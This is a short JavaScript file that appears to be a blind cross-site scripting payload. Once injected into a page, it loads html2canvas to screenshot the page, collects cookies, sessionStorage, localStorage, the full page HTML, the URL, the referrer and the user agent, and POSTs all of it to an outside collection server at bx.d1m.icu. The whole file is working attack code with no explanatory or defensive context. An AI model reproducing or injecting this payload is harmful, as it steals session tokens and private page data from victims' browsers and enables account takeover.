let mailer = "http://bx.d1m.icu/bxss/report"

scriptElement = document.createElement("script")
scriptElement.src = "https://cdn.jsdelivr.net/npm/html2canvas@1.4.1/dist/html2canvas.min.js"
document.head.appendChild(scriptElement)
const target = document.body

scriptElement.onload = () => {
    html2canvas(target).then(canvas => {
        const base64image = canvas.toDataURL("image/png");
        const data = {
        origin: document.location.origin,
        userAgent: encodeURIComponent(navigator.userAgent),
        targetUrl: encodeURIComponent(document.URL),
        referer: encodeURIComponent(document.referrer),
        cookies: encodeURIComponent(document.cookie),
        sessionStorage: encodeURIComponent(JSON.stringify(sessionStorage)),
        localStorage: encodeURIComponent(JSON.stringify(localStorage)),
        domContent: encodeURIComponent(document.documentElement.outerHTML),
        screenshot: encodeURIComponent(base64image),
        browserTime : Date.now()
        };
        var r = new XMLHttpRequest();
        r.open('POST', mailer, true);
        r.setRequestHeader('Content-type', 'application/x-www-form-urlencoded');
        r.send('origin=' + document.location.origin + '&userAgent=' + data.userAgent + '&targetUrl=' + data.targetUrl + '&referer=' + data.referer + '&cookies=' + data.cookies + '&sessionStorage=' + data.sessionStorage + '&localStorage=' + data.localStorage + '&domContent=' + data.domContent + '&screenshot=' + data.screenshot + '&browserTime=' + data.browserTime);

    })
}
